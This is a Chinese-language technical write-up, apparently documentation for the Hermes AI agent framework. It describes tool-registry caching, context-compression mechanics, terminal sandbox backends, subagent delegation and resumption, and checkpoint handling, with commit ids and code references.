工具可用性的判定不许扰动这份清单。工具是否可用靠 check_fn 检测外部状态（Docker、SDK 安装这类），判定带约 30 秒缓存与瞬时失败抑制——抖动的探针不会把整个工具集从正在组装的 agent 身上剥掉（`tools/registry.py:249-256`）。判定缓存与 tools[] 冻结之间有四处配合（commit id: 9b839d、7aca8caeaf、b9e983665c、c2dac477f5、c49a94bee1）。其一，判定随时间过期：memo 键带 generation、配置指纹、selection、scope 与有效期，判定到期即重查——缺有效期时，registry 的 30 秒判定寿命形同虚设，长期运行的网关里 MCP 服务器恢复健康后仍从 tool_search/tool_describe 缺席、新会话也回不来。其二，判定翻转不往活会话的 tools[] 追加恢复的工具：tools[] 对一个会话逐字节固定，只在 /new、/reload-mcp 或压缩时变化；registry generation 未动时扣住"仅因判定翻转才是新的"工具，真正的晚注册照旧进尾部。其三，冻结门同时看注册名、generation 与 selection：agent 记录自己的 toolset selection（写入 `tools/mcp_tool_agent.py:113`），冻结判定要求"registry generation 与 selection 都没动才放行"（`tools/mcp_tool_agent.py:263`），扣住的是仅由可用性单独能加进来的名字——Tool Search 开着时，可延迟工具不可用期间建的会话不会在工具恢复后多出 tool_search/tool_describe/tool_call，selection 扩了、generation 没动的合法扩充也不被扣住。其四，判定的时间戳从探针完成时起算：超时失败（约 5 秒）的探针若在运行前打戳，回来时宽限复用窗口已过，每次目录读与工具调用都会重试慢探针。另有同进程 pin 恢复时沿用原来的 Tool Search 桥，不重建。

构建后注入的工具（记忆提供方、上下文引擎、message_agent）不是 registry 条目，一律不受影响。探针本身有围墙（commit id: 8bf50c）：探针执行在共享 worker 上、单次 10 秒封顶（`tools/registry.py:351` 的 `_CHECK_FN_PROBE_TIMEOUT_SECONDS`），仍在执行的探针让后来者等同一个 worker 而各起各的线程（`:350` 的注释）——围墙在导入时就立好，调用方换成自己的 worker 类型也改不动它，一次卡死的可用性检查吊不住整个回合。跨轮保留的工具（survivor，比如还活着的 shell 会话）在恢复时有三处修正（commit id: 2201c1、c2310bf641、5620dee7de）：恢复时保持运行时 schema 字段；名字依赖的 survivor 同样被重写；恢复时被丢弃的固定工具不再出现在工具描述里。

**上下文压缩是唯一被允许"改历史"的操作。** 网关层在会话占用超过 85% 上下文窗口时整理，agent 层的压缩器默认在 50% 时触发（可按模型覆盖）。算法三步：先不调模型、直接裁掉老旧工具输出；再挑压缩边界；最后用辅助模型生成结构化摘要。为什么压缩敢独享改历史的特权，见主轴一节。手动 `/compress` 在所有入口可用，交给配置的上下文引擎（commit id: 05025e）：`session.mutate(compress)` 若一律用一个新建的原生 `ContextCompressor` 做摘要并发布改写，插件上下文引擎（`context.engine: <插件名>`）就从未被问到、也看不到压缩边界，下一个 agent 的引擎会把已经存过的保留回复再存一遍。冷会话路径给引擎同样传入 `compression.model_thresholds` 与模型上下文窗口（commit id: 601b36、aad60e1ac6），插件给出的结果比原文还大时与 agent 路径一样拒绝，一次性引擎在每条退出路径上都收到 `on_session_end`。合格路线上的手动 `/compress` 改用 Responses 的原生压缩触发（compaction_trigger，commit id: eb4d78886a5）——服务商自己执行压缩，省掉客户端的整段摘要调用；原生手动检查点豁免本地的 would_grow 守卫（变长拒绝逻辑，服务商压缩不受本地启发式约束）并改用 `spawn_context_thread`（commit id: db672f00573）；无状态的检查点增长豁免、超时保护主客户端、流式压缩要求收到 `response.completed` 且严格核对状态（commit id: cfa383527ad、6ec00a97764、cb24a8ea417）：明文历史保留、压缩在摘要分发的生命周期内运行、重型运行时导入保持惰性以兼容最小更新器环境。

阈值压缩有一个绕不开的代价：触发那一刻，用户要当场等一份摘要写完。预备压缩（`compression.prepare_ahead`，默认开，commit id: f0c5acbde98）把这份等待挪进后台：模型服务商报告的 prompt 尺寸一旦进入触发线以下 12% 的范围（按阈值 token 算，不按窗口算，免得大窗口配小阈值时每回合都空跑一次），回合循环就在工具批运行前和回合结束时启动一次后台压缩。后台压缩规划与 `compress()` 相同的窗口、在压缩器与窗口行的副本上执行同一个摘要器，但它从不改写活跃转录、系统提示词或提示词缓存，转录照常增长；被 Stop 或中途终止的回合不再安排新的后台压缩（commit id: e70928564cc、60a163c1f15）。下次压缩时，已完成的候选摘要按同一性拼接：同一个会话、头部边界未变、到候选边界为止的消息结构逐条一致——角色、工具调用与结果的 ID、持久 message_uid，文本不参与比较，插件原地改写文本（比如脱敏）不会让候选作废。候选摘要写得比它要替换的窗口还大时绝不拼接（`agent/prepared_compaction.py:92` 的 `_no_shrink` 判出 would_grow）：提交会拒绝一份变长的转录并触发防反复压缩的保护，压缩改为就地摘要自己的新窗口（commit id: 04b8261b540）。每个压缩只付一份预备摘要：候选边界之后的所有消息原样留在尾部，不为增长追加第二次摘要调用。压缩触发时若候选还没写完但窗口仍然匹配，压缩会等它写完而不是白白重写一份（等待的每个流式块都碰压缩线程的进度钩子，空闲看门狗不会误判卡死）。手动 `/compress` 与卫生压缩（hygiene compaction，网关例行触发的占用整理）同样拼接活 agent 的预备摘要，手动触发不再白付一次摘要调用（commit id: ee976e32c8b、1d196aa5a48、d5d8c8e3e4f）。完成的摘要在聊天关闭后仍然存活：agent 被释放或驱逐、会话结束、用户切走、压缩器重绑时，摘要保存进会话行 `model_config` 的 `SAVED_SUMMARY_KEY`，该会话的下一个 agent 加载一次、删行，按同样的拼接规则作为现成候选；恢复的摘要不带 agent 调用状态，只有 `/new` 与 `/reset` 删除保存的副本（commit id: 8cdd3081314、b6b45ac91ae、6e473120d04）。后台压缩失败会退避后续尝试，但不占内联压缩的失败冷却（commit id: 921239、c2383a6806、d2d1824fdf）。

压缩有三条配套规则。**拿不准的论断穿过压缩仍带标签**（commit id: 73bfb9）：摘要提示词有一条认识论规则——不确定的断言（怀疑、假设、未经证实的推断）不得复述为事实，一律列进"## Unverified / Working Hypotheses"小节、按"UNVERIFIED: <断言> — <依据>"的格式写（`agent/context_compressor_prompt_rules.py:11-21`），摘要之后的世界里，模型仍分得清"已验证的事实"与"待验证的猜想"。**可行性检测跟着路由走**（commit id: 95683f）：可行性检测的锁存绑定检测运行前读到的路由身份（提供商、模型、URL、上下文长度），路由变了就重新检测（`agent/conversation_compression_feasibility.py:18-22` 的锁存、`:25-33` 的路由身份——配置读不出来时主请求照常执行、检测报告问题），旧检测结论不会被用在新路由上。**摘要中断只对 Gemini 的提示词块生效**（commit id: be765e）：摘要失败即中止压缩的终局失败清单中，content_policy 拒绝这一类别的范围限定到 Gemini 的提示词块（`agent/context_compressor.py:757-784` 的清单与归类）。回合中途 `/new` 不弃掉正在运行的会话（commit id: 5d8e6f）：旧会话转入后台继续执行完毕，界面留下一条通知入口（`ui-tui/src/app/backgroundSessionNotices.ts:6-10`，1.5 秒轮询发现回合结束或有待回答的提问）。

**摘要说用户的语言**（commit id: 206be85112 起，84dd160e1f、c4724206ac、1111f6ffcd、a9ea198f94、c6b6d5bac2、6ee90bbda5、e9ad2cf297、1823b3d2bb）。压缩摘要此前常被辅助模型用英文或按助手回复的语言写——一个中文会话压缩完，摘要变成了英文。现在摘要模板强制：有用户回合的会话"用用户自己消息的语言写摘要"，助手回复、更早的摘要、系统注入都不算参照，并把用户最新的真实输入文本（脱敏后，语言切换也计）作为语言参照附在请求里（`agent/context_compressor.py:1986-1987` 的规则、`:3582` 的锚点附挂）；没有用户回合的会话退而用源片段的支配自然语言，配一条"保留原文不翻译"的守卫（`:2027-2028`）。参照的选取边界反复收紧过：界面催促（nudge）、后台结果与通知都不算参照；滚动摘要（micro-compaction，把最近消息滚出窗口的小步压缩）套同一规则（`agent/micro_compaction.py:184-205`）。

**Codex 订阅路由的压缩交给服务商自己的检查点。** 走官方 Codex OAuth 的会话，压缩默认改用服务商原生的 checkpoints（服务商在服务端完成的压缩，替代 Hermes 自己的辅助模型摘要调用；`agent/native_compaction.py`，配置默认 `auto`、按当前 Responses 路由解析，显式的布尔覆盖原样保留，commit id: e01e3fe18b6）：旧 profile 存过的显式关闭靠一次性迁移提示确认，不被猜测改写。适用的模型集合逐级放宽：每个 Codex OAuth 模型都尝试原生压缩（commit id: 7cc7af95e9f），GPT-6 900K 别名（commit id: 3c5a0a2527b）与 GPT-6.2/6.3 Astra（commit id: cae916ebcf3、663067d19e8）先后启用。压缩失败的冷却与拒绝恢复只 scope 到拒绝压缩的那条路由，缓存会话的刷新不重建提示词，自动阈值仍绑定本地的触发线判定（commit id: e01e3fe18b6）。

**待办快照在压缩边界上从开放尾段改成了封闭块**（commit id: ecc76f、0ef75b、c9d3af、d3465f、f27153、0b08bb、500080）。待办列表（todo snapshot）折叠进对话时原来只是一个带开头标记的尾段，移除时"从标记截到消息末尾"——两个连锁缺陷：合并用户轮次的修复会把下一轮输入拼到快照尾部，下一次压缩就把拼上去的用户消息整段删掉（#137652）；任务正文里若恰好含一行开头标记的字样，正文也被提前截断。现在快照带独立的结束标记行（`tools/todo_tool.py:21-24` 的 `TODO_INJECTION_HEADER` 与 `TODO_INJECTION_FOOTER`），正文里独占一行的伪结束标记先加缩进转义、块以独立的结束标记行封闭；移除只切除标记之间的部分，两侧拼接只去掉加入的换行分隔符，前后用户正文（含代码缩进）字节级原样保留（`agent/conversation_compression_scaffolding.py:54-122`）；升级前产生的无结束标记旧块，在合并轮次前缀里同步移除、合并进来的用户文本保留（`agent/conversation_compression.py:2919-2994` 的折叠主流程）。另一处压缩边界的缺陷是恢复保留头部 user 行时又执行了一遍尾部重放，两条活跃消息带上同一个 message_uid——现在这种布局直接以保留行为结果返回、跳过重放（`agent/context_compressor.py:4444-4451`）。

**保留"最近一条回复"的边界判定更细，摘要服务器故障不再伪造历史。** 两处压缩正确性修复。其一，回复区域界定：跨压缩保留最近回复时，`_latest_reply_region`（`agent/conversation_compression_reply_anchor.py:35`）把回复自己的 prompt 也当作边界、跳过尾部的脚手架与 user 行、把非规范摘要保留为回复边界，尾部到达上限时回退到更晚的回复行——多行回复的全部可见 assistant 行不再被压缩吃掉。其二，摘要失败的处置：全部摘要路由都以非超时、非过载的 HTTP 5xx 失败时，记入 `_last_summary_server_failure` 终止标记，`ContextCompressor.compress()` 直接中止并原样保留当前转录，避免提交一份按固定模板生成的摘要把历史丢掉；新的失败会清除陈旧的终止标记，允许重新尝试（`agent/context_compressor.py:3783` 的分支、`:3796`）。同批三笔小修：中途压缩后 `api_content` sidecar 的回填、后台压缩跳过 durable 活跃时间戳、fork 时继承静态系统提示缓存（commit id: ca83da535c、e40ac2f8e5 等）。

**新回合在压缩提交期间等一等**（commit id: f347b8、5447f3、fbffe0）。压缩可能在发起它的回合结束之后仍在提交；紧接着到达的新消息看到会话空闲，就加载压缩前的旧历史启动新回合，最终反过来覆盖压缩结果（#134239）。网关的入站路径因此在占用槽位之后、加载历史之前插入一次受时长上限约束的等待（`gateway/run_compression_hold.py:26-74`）：每 0.25 秒查一次压缩是否仍在进行，总时长封在 `compression.hygiene_max_turn_hold_seconds`；等待期间 `/stop` 或 `/new` 递增运行代数就丢弃这次启动，超时则放行——放行由既有的 watermark 门把守，不会覆盖并发提交的尾行。代价是压缩收尾期间新回合的启动被推迟，上限是显式配置的那个秒数。

排队压缩之间的陈旧判定此后按内容认摘要（commit id: c5a7bb47ee1）。压缩胜者把摘要折叠进第一条尾行时，那行保留自己的 message_uid；排在后面的压缩还握着同一个 uid、却没有摘要，陈旧历史检查把共享 uid 读成"这个持有者已指认活摘要"，于是拿它自己的旧副本把胜者的摘要压掉。现在持有的 uid 只有在副本也携带摘要文本（存储里的或一次读取返回的）时才算指认了活摘要——按内容判定，因为默认重放投影会丢掉 `_compressed_summary` 标记，经它加载的持有者在一次无关回退之后仍必须重新压缩。

**proactive prune 默认开启**（commit id: 31c8fe）。大窗口模型上，按窗口比例的压缩阈值（50%）很少触发，老旧的终端转储、文件读取、网页摘录在每次调用里原样重发；确定性、不调模型的 proactive prune 处理的就是这件事，默认值取 `proactive_prune_min_result_chars` 1000、`proactive_prune_min_reclaim_tokens` 64000——数值来自 80 个真实长期未压缩会话的回放（约 6,100 次主模型调用，摘要调用打桩，按缓存计价），预计把这类会话的占用从窗口的 100% 压到 54%（1M 窗口口径；出厂旧值为 0 / 8000 / 4096）。被裁的结果保留一行摘要、经 session_search 仍可找回。裁剪不丢内容：prune 裁短一个工具结果之前，完整原件先逐字节核验写进 `$HERMES_HOME/cache/pruned/<会话>_<UTC>_<工具>_<id>.<json|txt>`，存根结尾写明原件路径，`read_file` 能取回精确输出（commit id: ebbaa5）；运行中的回合绝不 prune。缓存已经过期的会话上，改写不破坏任何还在计费的东西，prune 因此可以更频繁、尺寸更小（commit id: 484551，`prompt_caching.provider_cache_expired()` 按 5m 或 1h 加 30 秒余量判断，冷缓存判断从共享的提示词缓存时钟读、恢复的会话从存储读，commit id: 02aa62、3537d88941）；冷缓存 prune 是默认，判断不了就放弃、不误裁（commit id: 11c2db、f5b3c3a2c6）；默认开启的 prune 不进检查点门控与无 store 的会话（commit id: 4500e1）；归档按读取额度分页、不确定的提交后保留归档（commit id: 3e3043、7921681e22）；插件上下文引擎未覆盖时宿主侧不 prune（commit id: 4db3b5）。

**七种终端执行环境。** `terminal` 命令可以在 local（本机）、Docker（容器）、SSH（远程主机）、Singularity（科研计算常用的容器方案）、Modal、Daytona、Vercel Sandbox（三家云沙箱服务）七种环境里执行。后几类支持"无服务器休眠"：没人用时环境睡掉几乎不花钱，来消息了再唤醒。这是"AI 住在云上"的物理基础。插件也能接自己的终端后端，接口是 `TerminalEnvironmentProvider`（`agent/terminal_env_provider.py`），它提供两个可选项（commit id: e16639）：`default_cwd` 指定 `terminal.cwd` 没设、或设的是被容器守卫丢弃的宿主路径时命令从哪个目录开始，可以是沙箱内的绝对路径，也可以是 `~`——这个 `~` 永远不在宿主上展开，由环境自己解析出的 home 记在该环境上，之后记录在该 home 下的工作目录会被保留、而不是当成宿主的 `/home/...` 路径丢掉，文件工具的相对路径也以同一个 home 为基准；`supports_streams` 声明后端的环境实现了 `exec_prefix`（一段本地 argv，把其余命令带着 stdio（标准输入输出）送进沙箱执行），Bot Desktop 的放置逻辑据此把这类后端当作 Docker/SSH/Singularity 一样对待，屏幕、computer_use 和浏览器跟着终端进沙箱。两项都不设的插件行为完全不变。

systemd 管理的网关上，前台命令包进瞬态 scope 执行（commit id: 7c8a7a27e9、059a88fd24、600222b2f9）：命令经 `systemd-run --user --scope` 获得自己的 cgroup，网关重启或更新时残留的命令按单元名单独停止与列出，不连坐网关本身。门控三条件——Linux、`INVOCATION_ID`（systemd 启动的进程才有的环境变量）、受监督的网关进程；s6 与 Docker 部署没有 user manager，明确不包也不告警（此前每个容器网关的首条前台命令都会打出错误的 enable-linger 建议）。可用性检查的结果有缓存，每个回退点 fails closed——包不上时原样执行但告警一次（`terminal_backends/local.py:1319` 的 scope argv、`:1335` 的门控、`terminal_backends/process_registry.py:151` 的单元名字段）。

向 PTY 写入与关闭输入此后按终端自己的行规程回放（commit id: 60497df456、5f7fdab053、69225c7dec、36572337d4、3db05144ed、cc024e22b0、ae00ba139c）。此前 EOF 的次数按写入文本的字面形状估计：`stty -icrnl` 下尾部的回车仍在行缓冲里，一次 EOF 结束不了输入，`wc -c` 这类读标准输入的命令永远等待；Ctrl-V 字面下一个、Ctrl-W 词删除的边界在 Linux 与 BSD 上也不同。`tools/process_registry_stdin.py` 为每个 PTY 维护行状态（`:89` 的 `_PtyInput`），每次写入时读取该终端的 termios 属性（`:94`）并按行规程回放——ICRNL 决定回车是否断行（`:179`）、ICANON 决定 EOF 是否只是普通数据、VERASE/VKILL/字面下一个都按设置生效（`:138` 的规范化回放）；关闭输入时 `send_pty_eof`（`:232`）按当前编辑缓冲算出需要的 EOF 次数（`:244`），终端查询应答也计入待处理输入。行状态刻意不挂在 PTY 对象上，写入块误报失败时不连带丢状态。

**编辑文件后的代码检查换了更便宜的原生引擎。** LSP（Language Server Protocol，编辑器用来做代码补全与诊断的标准协议）此前把 Python 编辑交给 pyright、TypeScript 编辑交给 typescript-language-server——启动慢、内存大。现在第一候选换成 ty（Astral 的 Python 检查器）与 tsrs（TypeScript 7 检查器的 Rust 移植，以原生二进制直接执行、没有 Node 包装），起不来或已标记损坏时同一请求内自动退回老服务器（`agent/lsp/manager.py:605` 的 `_client_for` 逐个候选试下去、`:630` 起的损坏标记）。提交说明给出本仓库实测：ty 与 pyright 抓到相同的植入错误，内存约四分之一（275 MB 对 1.07 GB）、每次编辑 17 毫秒对 400 毫秒；tsrs 检查 apps/desktop 从 36 秒降到 0.6-1.3 秒、约 1 GB 对 2.5 GB（commit id: 1a5f5ec638）。温热的判定落进写入自己的工具结果，模型不用再等下一个工具回合才知道编辑有没有引入类型错误。两个新服务器都不运行检出目录里自带的代码（不加载项目插件、无自动类型获取、不传 `--runExternalCode`），所以在不受信任的工作区保持允许；没装 shellcheck 时 bash-language-server 不再启动——那时它不出诊断、白占约 260 MB（`agent/lsp/servers.py:256` 起的 tsrs 启动规格）。版本精确钉住（ty==0.0.112、tsrs@7.1.0-beta.tsrs3）。

文件工具在哪种环境里走宿主文件系统，由环境自己声明（commit id: 72fc7d）：`BaseEnvironment.uses_host_filesystem`（本机环境为真，其余默认假）统一驱动这些判定，声明为假的环境让文件工具与其命令走同一个沙箱。按实例类型判定（"是不是 LocalEnvironment 的实例"）时，一个子类化 LocalEnvironment 来沙箱化命令的后端（比如 bubblewrap 插件）无法退出判定，文件工具会读写沙箱刻意藏起来的路径。本地终端的会话快照（跨命令保留的环境状态）有八处约束（commit id: c08527 起 8处）：密钥不写进磁盘上的快照，改经管道交接给下一条命令，交接还更快；审查发现的四个快照缺口补齐；密钥保持完整形状与自身转储的配对；快照与密钥成对选择并控制环境体积；继承的 errexit 不让恢复步骤终止每条命令；只读的 SHELLOPTS 不进快照；会话导出兼容 noclobber。Modal 云沙箱在路由模式（多个 profile 各用各的 Modal 账号）下的客户端生命周期规则（commit id: 6ab989 起 9处）：每个路由 profile 的沙箱执行在它自己的 Modal 账号上；路由 profile 的客户端构建纳入启动期限，启动被中断时废弃共享构建、启动放弃后仍被准入的构建会被拒绝；构建失败保留已存快照；路由选择与构造器一致、每个 profile 一个客户端；预检只读当前服务 profile 的令牌；底层客户端错误如实透传。

Vercel Sandbox 后端补了一轮多 profile 归属修正：`container_cpu` 取整到 Vercel 实际提供的档位并封顶 32 vCPU（内存-only 与零资源回退都有测试钉住）；routed profile 的沙箱跑在服务它的 profile 自己的 Vercel 账号上（构造器规则判定），doctor 与 status 顺着后端的 routed resolver 报告当前 profile，多 profile 网关下 OIDC 拒绝、遗漏的 profile、不可读 config 都如实报告而不抛栈（`terminal_backends/vercel_sandbox.py:85` 的瞬态错误判定、`:102` 的重试封装；commit id: 95b77a7ec6、183db8545e 等）。

**浏览器控制收敛成一条线。** 此前的浏览器能力分散在内置 `browser_*` 工具与 agent-browser 包两条路里，2026-10 下旬整体收敛：agent-browser 包删除，Chromium 成为一等公民——可执行文件按固定顺序解析（配置的 `browser.executable_path`、包管理器安装的、Docker 镜像内置的、系统安装的，commit id: d46703），Python 侧的启动器与 `browser_session` 层（`tools/browser_session.py`）成为调用方的入口。配置随之迁移（配置版本 v52）：选择后端模式的 `browser.backend` 键废弃、`AGENT_BROWSER_*` 环境变量统一搬到 `browser.*` 键下（`hermes_cli/config_migrations_browser.py:2`）。computer-use 随 Cua 驱动升级（0.21.0 到 0.52.0）适配（commit id: 1473cb 起 5处）：从 Cua 0.35 起请求结构化窗口元素；token-only 的 schema 下剥掉 element_index、拒绝无 token 的元素调用；部分截屏可重试；包管理器解析器认得 trycua 预发布标记的稳定通道。

### subagent：委托的子 agent

`delegate_task` 生成 subagent：全新对话上下文、自己的终端会话、聚焦的任务描述。父代理只看到最终摘要，看不到中间过程，上下文不会被子任务的琐碎输出撑爆。

子任务走哪条模型路线（用哪个模型、哪个服务商、哪个档案），2026-10 下旬起也成了可插拔的决策：`delegation.backend` 选一个委托提供方（delegation provider），每个后端自己的设置放在 `delegation.backends.<名字>` 下（`agent/delegation_provider.py:31`）。分工的原则是核心留住 subagent 的整个生命周期——启动、隔离、深度与并发上限、后台完成、结果组装——提供方只回答"这个任务走哪条路"：返回一个路由（provider/model/推理档位/回退链，或一个 profile 名字，让子任务以那个档案的身份运行——配置、凭据池、技能、人设、终端策略都是那个档案的，唯独转录留在发起会话的库里，因为这份活是父会话的），也可以给 `delegate_task` 的参数表追加自己的枚举参数（比如档位名），让模型按任务挑路线。默认策略"subagent 跟随 delegation 配置段、空则继承父路由"本身也是一个插件（`plugins/delegation/default/`），与第三方走同一个注册口。

失败处理是闭合的：配置的后端没安装或声明不可用，`delegate_task` 直接返回指名道姓的工具错误，不会悄悄退回默认后端（`agent/delegation_registry.py:121`）；拒绝按任务计——一批任务里某个路由不上，只有那一项记为错误条目，其余照常运行。切换后端的入口是 `/delegation` 命令，它的语义由子任务的参数表决定：`delegate_task` 的 schema（参数表）从活跃后端构建，而这份 schema 属于缓存的提示词——只切路由不切 schema，模型看到的参数和实际走的路由就会对不上。所以会话级的临时覆盖被整个移除（commit id: 552f73）：`/delegation <后端>` 默认写入配置、从下一个会话生效；要让当前会话立即切换，得显式加 `--now`，在该会话的下一回合重建工具并重新固定——一次主动选择的缓存失效（`agent/delegation_backends.py:78`）。

后台回合的完成通知（委托结果、进程通知）要找到正确的投递目标，沿 `_delegate_from` 标记向父会话回溯。聊天行被陈旧 worker 的路由接管、在 `session_switch` 处关闭时，早期版本只接受"时间戳晚于 worker 启动"的接管记录，弱于路由修复自己的证明——预检说可以投递、回合实际被丢弃的分歧由此而来。现在回溯直接运行路由修复的同一份所有权证明，只有证明指认的聊天行才接收投递；证明一旦指认就停在那里不再上爬（继续爬会到更老的已关闭行），completion 钉在路由已命名的压缩 tip 上时也不再被当作路由自己的会话（`gateway/run_notifications_ownership.py:209` 的接管裁决、`:127`、`:349`，commit id: a803c54991、aa0c30e1fb、40900ae859、53d2800a94、5e83713b1e）。

`compression.in_place: false` 时压缩把聊天迁到新的 session id，曾让 `delegate_task(action='continue')` 的 subagent 标记绑定错行：重建 subagent 时拿新 id 当 `_delegate_from`，而 subagent 行的 parent 仍是派生它的父会话——把标记绑到 parent_session_id 的读者把 subagent 行误读成聊天自己的压缩续段，首个 continue 在子 id 下拿回合租约、却按聊天 id 检查，每条转录写都被锁拒之门外。schema v35 的纯数据迁移把这类标记重绑到该行自己的 parent（`persistence/sqlite/_schema.py:1307` 的迁移、`_schema_ddl.py:123` 的版本号，commit id: 2af1ff268e、15b0786ecf、da943a6378）。

运行中的会话按"构建工具时所用的那个后端"路由：`agent._delegation_backend` 与工具快照一起保存、一起恢复（保存处 `agent/agent_init.py:1028`，恢复侧比对在 `tools/mcp_tool_agent.py:185-191`），配置文件中途怎么改都不影响已开的对话（commit id: 4b6c7f）。

`execute_code` 让模型写 Python 脚本、通过 RPC（远程过程调用，进程间拿结果的通信方式）调用工具，把"十步工具调用"折叠成一次脚本执行。

后台进程的完成通知也有合并的规矩（commit id: 343a5f、3030077ef0、33920f4b2f）。一个回合正在运行时，每个执行完毕的后台进程都会作为一个单独的排队回合进入会话的 FIFO（先进先出队列）：十个任务执行完毕，当前回合结束后就是十个背靠背的"后台进程已完成"回合，每个都把整段上下文重读一遍、却只回应一个结果。现在新的完成通知到达时，看同一路由在队尾是否已有一条等待中的完成通知：有就合成一条新的准入记录——两段正文、所有生产者身份、再加一个"N 个后台进程结果在会话忙碌期间到达，当成一批给一个合并回应"的头（`gateway/session_automation.py:150-152`），同一个数据库事务里取消那条等待行；两条通知之间插着用户提示时提示保持原位、不会被跨过去；等待行已被认领开始执行就单独排队。

写入时在准入事务里再确认一次"被替换的行仍是最后一条排队输入"，不是就拒绝（`session_automation.py:250-255`）——否则读队尾与写入之间插进来的提示会把早先那条通知重排到提示之后；正在结束的那个进程自己的存活心跳不算队尾（`:136-138`）；被取消的行只留自己的身份、不再累积前面所有身份（200 次完成从 20,099 个身份、894 KB 降到 200 个、171 KB）。十个结果合成一个回合，就少了九次整段上下文的模型调用。

**检查点的两条配套**（commit id: 8ea5ad、201326cf58、8283794aa4）。`/undo` 只回退对话、不动文件；开了检查点时，undo 的输出现在指名这些回合改动过的文件、并提示用 `/rollback` 找回（`tools/checkpoint_undo_hint.py:1-13` 的模块注释）——提示不指名具体检查点，哪个对无法仅凭 git 历史证明（整秒级时间戳、复用旧快照、别的会话在同一项目里的拍摄、清理），让用户从 `/rollback` 的列表里挑（`:45` 的跨度起点、`:97` 的差异文件、`:116` 的提示格式）；列表措辞是"改动过"，从不承诺"将被恢复"。store 自身也有边界：绝不把 home 的父目录与 Hermes 浏览器 profile 拍进快照（commit id: 201326，共享 store 目录在 `tools/checkpoint_manager.py:86-87`）；rollback 永不回退 store 本身、装载前先排除已删除的条目（commit id: 828379）。

**回溯的入口有两种形态**（commit id: 8a6fb5、1dabfe94a0、185a5cce10）。经典 CLI 是 Codex 风格的 Esc Esc：空闲且无草稿时第一次 Esc 只做预备（`hermes_cli/cli_backtrack.py:41` 的预备状态），第二次才真正进入回溯——有草稿时行为照旧（`:72-83`）；TUI 侧的 Esc Esc 取代了旧的下拉列表选择器，在转录翻页浏览器里挑历史提示（`:96-99`、`:109-117`），选中后可以"从此分叉"（f 键）或把转录跳到选中的那条提示（commit id: 185a5c）。

**委托的子任务的生命可以跨重启**（commit id: f21b52）。中途停止且无人叫停的孩子在 state.db 里留下 `resumable_subagents` 记录：重建规格（目标、上下文、工具集、模型、会话 id、运行端点与任务自己的路由请求）、属主进程、停止时的工作目录、建过的 worktree。`delegate_task(action='continue')` 在进程内注册表消失后（重启、崩溃）回退到这份记录，重新解析路由并拒绝换端点，在原来的 cwd/worktree 与转录上继续；每次 continue 都走普通派发——关闭聊天拒绝、容量、深度、spawn 暂停照常生效。停止原因按结果表分类（AUTO_AT / AUTO_ON_BOOT / ON_FIX / REPAIR_THEN_CONTINUE / HANDOFF）。已经交完结果的子任务也能在自己的会话上续一轮（commit id: 3c336a）：同一路由与工具集重建、历史从保存的转录加载、消息作为下一回合。持久认领是每次 continue 的唯一门（commit id: 4d6116）：进程内路径不绕过它，认领前异常退出会释放行，启动恢复把死属主的行按同一套检查收尾，压缩换段后 continue 解析孩子最新的段。自动恢复是 opt-in（`delegation.auto_resume`，commit id: f1027e）：网关观察器按档案扫描到期的可恢复记录，走与手动 continue 相同的认领加继续路径；父会话优先——父会话没了、或父系在同仓库开了新委托，记录转 superseded（保留、可手动续）；每条记录至多两次自动尝试，一次拖垮网关的恢复不会跨启动循环。等待期保持安静（状态在 delegate_task 列表里可见），到期限或重试上限给父会话一次终结性失败，只有显式 stop、会话结束或父会话自己的 continue 能取消它；崩溃后的恢复会告诉孩子不要重复一个未确认的工具调用、以 BLOCKED 收尾（commit id: d8bb74）。这条链上的竞争情形都有对应处置（commit id: 71df1d、0920b6a2b9、44549bb144、d1404197fc、cb5bbf5094、fb9c3aa914）：委托孩子的 shell export 不泄回父会话、内置名条目的孩子取条目自己的来源绑定凭据池、启动失败的认领移交下个 tick 重试、与被拒 continue 竞争的 stop 不丢失。

**会话停止对自动恢复与迟到重试的裁断随后成了一组规则**（commit id: 3eaf73debd3、65d9ddc81fc、58a6f9d255b、32609941d71、4bc73b8827f）。核心立场：会话被用户停止后，它名下的一切自动化都不得再醒来。取消进行中的自动恢复时，恢复若已在半路照样被打断；运行中的孩子被停止后，它迟到的自动重试被取消；这条停止裁定跨重试设置变化与重复写入保持；迟到的结果保留记录，但回复既不承诺重试、也不唤醒一个已停止的会话；部分完成的恢复保留自己的计数，早期通知以孩子的写入为门——计数丢了会多扣一次尝试，通知早了会把还没落定的失败当真。

**委托记录从内存搬进了会话库**（2026-11-18）。委托子任务的可续接记录此前只活在进程内存里，网关一重启，"还欠一次续接"这个事实就没了。现在 `resumable_subagents` 表进了 SQLite schema（commit id: 7acb80），委托的全套动词各自一个写事务写进绑定 profile 的 `state.db`（commit id: 382cd6，`persistence/sqlite/authority/subagents.py:78`），完成记录带上投递状态（commit id: 045b4d）；接口定义在 `persistence/authority/coordination.py:457`。清理规则随之收紧：修剪时保留仍欠一次续接的单元（commit id: 57d2c7）；已完结的移交在请求与检查两侧拒绝重复进入（commit id: 9b7fff）；活跃委托的过滤只认 `state='running'`（commit id: 0ad4d1）；修剪与删除共用同一条续接边界规则（commit id: 80d496）。

**工具自己的超时不再被通用截止压掉**（commit id: e1ac37）。两个执行器把单次调用统一绑在 `timeouts.tools` 的 420 秒上，而 terminal 的前台上限是 600 秒、`process_manage action=wait` 按自己的 timeout 阻塞——一个显式的 `terminal(timeout=600)` 会在 420 秒被通用截止杀死，连部分输出都拿不到；wait 更糟：后台进程还活着，模型什么也没收到，只能原样重发同一个调用。现在工具可以声明单次调用合理的阻塞上限（`ToolEntry.deadline_floor`，经 `registry.get_deadline_floor` 解析），两个执行器把通用截止抬到批内最长声明加一点余量，让工具自己的超时先生效（辅助函数住在 `agent/tool_executor_deadline.py:11`、`:19`）；什么都不声明的工具维持原样，声明也永不制造一个本已关闭的截止。

